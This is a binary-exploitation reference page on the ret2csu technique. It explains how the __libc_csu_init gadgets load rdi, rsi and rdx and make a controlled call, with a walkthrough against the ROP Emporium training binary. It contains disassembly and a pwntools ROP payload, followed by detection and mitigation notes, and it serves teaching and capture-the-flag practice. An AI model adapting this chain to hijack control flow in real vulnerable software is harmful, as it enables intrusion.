# ret2csu

> Reuse the compiler-emitted `__libc_csu_init` "universal gadget" to load the System V argument registers (rdi/rsi/rdx) and make a controlled call, when ordinary `pop rdi/rsi/rdx` gadgets are scarce.

## Mechanism

!!! note "The invariant"
    The x86-64 System V ABI passes the first three integer arguments in `rdi`, `rsi`, `rdx`. To call a function with controlled arguments via ROP you need gadgets that load those registers. `pop rdi; ret` and `pop rsi; ret` are common, but a gadget controlling `rdx` is notoriously rare in stripped/static binaries — which blocks calls like `mprotect(addr, len, prot)` or `write(fd, buf, n)` that need a third argument.

    `__libc_csu_init` — the CRT routine that runs the `.init_array` constructors before `main` — is statically linked into virtually every non-PIE C binary, and it ends with a fixed, attacker-friendly instruction sequence. It yields **two chained gadgets**:

    - **Gadget 1 (the populate gadget)** — a clean epilogue that pops six callee-saved registers:
      `pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret`
    - **Gadget 2 (the mov/call gadget)** — moves three of those registers into the argument registers and makes an indirect call:
      `mov rdx, r15; mov rsi, r14; mov edi, r13d; call qword [r12 + rbx*8]`
      followed by `add rbx, 1; cmp rbp, rbx; jne <gadget2_loop>` and then Gadget 1's pop chain again.

    The key insight is the mapping: set `r15 → rdx`, `r14 → rsi`, `r13 → edi`, and `r12` = a pointer to a pointer-to-the-function-to-call, indexed by `rbx`. Choosing **`rbx = 0`** makes the call resolve to `[r12 + 0]`; choosing **`rbp = 1`** makes `cmp rbp, rbx` (after `add rbx,1` → `rbx=1`) compare equal, so `jne` is *not* taken and the loop runs **exactly once** before falling through to the pop chain.

## Walkthrough

Using ROP Emporium's `ret2csu` (x86-64, non-PIE, GCC 7.3.0). `objdump` shows the two gadgets inside `__libc_csu_init`:

```
0x400880:  mov    rdx, r15
0x400883:  mov    rsi, r14
0x400886:  mov    edi, r13d
0x400889:  call   QWORD PTR [r12 + rbx*8]
0x40088d:  add    rbx, 1
0x400891:  cmp    rbp, rbx
0x400894:  jne    0x400880
   ...
0x40089a:  pop    rbx
0x40089b:  pop    rbp
0x40089d:  pop    r12
0x40089f:  pop    r13
0x4008a1:  pop    r14
0x4008a3:  pop    r15
0x4008a5:  ret
```

The chain: return into Gadget 1 (`0x40089a`) to load the six registers, then return into Gadget 2 (`0x400880`) which moves them into the argument registers and calls `[r12 + rbx*8]`. With `rbx=0, rbp=1`, `r12` points at a writable/known qword holding the target's address, and `r13/r14/r15` hold the three arguments:

```python
from pwn import *
csu_pop = 0x40089a   # gadget 1: pop rbx;rbp;r12;r13;r14;r15;ret
csu_mov = 0x400880   # gadget 2: mov rdx,r15;mov rsi,r14;mov edi,r13d;call [r12+rbx*8]
ptr     = 0x600e48   # r12: address of a qword that holds the function pointer to call

payload  = b'A'*40                       # overflow to saved RIP
payload += p64(csu_pop)
payload += p64(0)                        # rbx = 0  -> call [r12 + 0]
payload += p64(1)                        # rbp = 1  -> loop runs once (cmp rbp,rbx after rbx=1)
payload += p64(ptr)                      # r12 = &func_ptr
payload += p64(0xdeadbeef)               # r13 -> edi (arg1, LOW 32 bits only)
payload += p64(0xcafebabe)               # r14 -> rsi (arg2)
payload += p64(0xd00df00d)               # r15 -> rdx (arg3)
payload += p64(csu_mov)                  # execute the mov/call gadget
```

??? example "What the gadget leaves on return"
    After Gadget 2 runs the body once, `add rbx,1` makes `rbx=1`, `cmp rbp,rbx` is equal, `jne` falls through, and execution reaches the pop chain again — consuming **seven** more 8-byte slots from the stack (`rbx, rbp, r12, r13, r14, r15`, plus the final `ret` target). Account for these padding qwords when laying out what comes after the call, e.g. a second `pop rdi; ret` to fix up `rdi` to the full 64-bit value before the real target call.

!!! warning "edi is only 32 bits, and the gadget moves before it calls"
    - `mov edi, r13d` loads **only the low 32 bits** of `r13` into `rdi` (and zero-extends). If your first argument is a full 64-bit address (e.g. a `/bin/sh` pointer for `system`), this gadget alone cannot set it — use ret2csu to control `rdx`/`rsi`, then a separate `pop rdi; ret` for the 64-bit first argument.
    - The gadgets are **GCC/version-specific**. Newer GCC, `-fno-plt`, LTO, or PIE builds may emit a different `__libc_csu_init` (or none — recent glibc/GCC use `__libc_start_main` with no such gadget). Always disassemble the *actual* target; do not assume the offsets above. PIE also breaks the hardcoded addresses, requiring a prior leak.

## Detection

- Not a memory-corruption bug itself — it is *exploitation* of a stack/control-flow hijack. Detect the underlying overflow with ASan/stack canaries; detect the ROP chain at runtime with CFI / shadow stacks (Intel CET).

## Mitigation

- **PIE + ASLR** randomizes `__libc_csu_init`, so the gadget addresses are unknown without a leak.
- **CET shadow stack / Intel IBT** and compiler **CFI** break the indirect `call [r12+rbx*8]` and ROP returns.
- Newer toolchains that no longer emit the classic `__libc_csu_init` epilogue remove the universal gadget entirely.

## References

- [ROP Emporium — ret2csu challenge](https://ropemporium.com/challenge/ret2csu.html)
- [ROP Emporium ret2csu writeup (meowmeowxw)](https://meowmeowxw.gitlab.io/wargame/rop-emporium/7-ret2csu/)
- [HackTricks — Ret2csu](https://book.hacktricks.wiki/en/binary-exploitation/rop-return-oriented-programing/ret2csu.html)

See also: [return-oriented-programming](return-oriented-programming.md), [ret2libc](ret2libc.md), [ret2syscall](ret2syscall.md).
